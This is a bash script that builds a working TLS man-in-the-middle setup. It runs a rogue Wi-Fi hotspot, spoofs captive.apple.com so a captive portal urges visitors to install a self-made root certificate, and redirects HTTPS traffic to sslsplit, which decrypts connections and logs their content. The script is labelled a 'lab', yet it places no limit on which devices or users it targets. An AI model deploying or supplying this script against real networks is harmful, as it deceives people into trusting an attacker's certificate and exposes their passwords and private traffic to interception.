#!/bin/bash

AP_INTERFACE="wlp0s20f0u2"
INTERNET_INTERFACE="wlo1"

AP_IP="192.168.50.1"
SSL_PORT="10443"

LAB_DIR="/tmp/mitm-lab"
CERT_DIR="$LAB_DIR/certs"
PORTAL_DIR="$LAB_DIR/portal"
LOG_DIR="$LAB_DIR/logs"

echo "[1] Creating directories"

mkdir -p $CERT_DIR
mkdir -p $PORTAL_DIR
mkdir -p $LOG_DIR
mkdir -p $LOG_DIR/ssl-data

echo "[2] Stopping previous services"

sudo pkill hostapd
sudo pkill dnsmasq
sudo pkill sslsplit
sudo pkill python3

sudo iptables -F
sudo iptables -t nat -F

echo "[3] Configuring AP interface"

sudo ip link set $AP_INTERFACE down
sudo ip addr flush dev $AP_INTERFACE
sudo ip addr add $AP_IP/24 dev $AP_INTERFACE
sudo ip link set $AP_INTERFACE up

echo "[4] Creating hostapd config"

cat <<EOF > $LAB_DIR/hostapd.conf
interface=$AP_INTERFACE
driver=nl80211
ssid=LabTestWiFi
hw_mode=g
channel=6
auth_algs=1
wmm_enabled=1
EOF

echo "[5] Starting hostapd"

sudo hostapd $LAB_DIR/hostapd.conf > $LOG_DIR/hostapd.log 2>&1 &

sleep 2

echo "[6] Creating dnsmasq config"

cat <<EOF > $LAB_DIR/dnsmasq.conf
interface=$AP_INTERFACE
dhcp-range=192.168.50.10,192.168.50.100,12h
dhcp-option=3,$AP_IP
dhcp-option=6,$AP_IP
address=/captive.apple.com/$AP_IP
EOF

echo "[7] Starting dnsmasq"

sudo dnsmasq -C $LAB_DIR/dnsmasq.conf > $LOG_DIR/dnsmasq.log 2>&1 &

echo "[8] Enable routing"

sudo sysctl -w net.ipv4.ip_forward=1 > /dev/null

sudo iptables -t nat -A POSTROUTING -o $INTERNET_INTERFACE -j MASQUERADE

echo "[9] Generating certificates"

cd $CERT_DIR

openssl genrsa -out ca.key 2048 > /dev/null 2>&1

openssl req -x509 -new -nodes \
-key ca.key \
-sha256 \
-days 3650 \
-out ca.crt \
-subj "/C=US/ST=Lab/L=Lab/O=MITM Lab/CN=MITM Secure Root CA" \
> /dev/null 2>&1

openssl x509 -in ca.crt -outform DER -out ca.cer

echo "[10] Creating captive portal"

cp $CERT_DIR/ca.cer $PORTAL_DIR/

cat <<EOF > $PORTAL_DIR/index.html
<html>
<head>
<title>Lab WiFi Portal</title>
</head>

<body>

<h2>Lab WiFi</h2>

<p>Install the certificate to continue.</p>

<a href="ca.cer">Install Certificate</a>

</body>
</html>
EOF

echo "Success" > $PORTAL_DIR/hotspot-detect.html

echo "[11] Starting portal web server"

cd $PORTAL_DIR
sudo python3 -m http.server 80 > $LOG_DIR/webserver.log 2>&1 &

echo "[12] Redirect HTTP"

sudo iptables -t nat -A PREROUTING -i $AP_INTERFACE -p tcp --dport 80 -j REDIRECT --to-port 80

echo "[13] Redirect HTTPS"

sudo iptables -t nat -A PREROUTING -i $AP_INTERFACE -p tcp --dport 443 -j REDIRECT --to-port $SSL_PORT

echo "[14] Starting SSLsplit"

sudo sslsplit \
-k $CERT_DIR/ca.key \
-c $CERT_DIR/ca.crt \
-l $LOG_DIR/connections.log \
-S $LOG_DIR/ssl-data \
https 0.0.0.0 $SSL_PORT
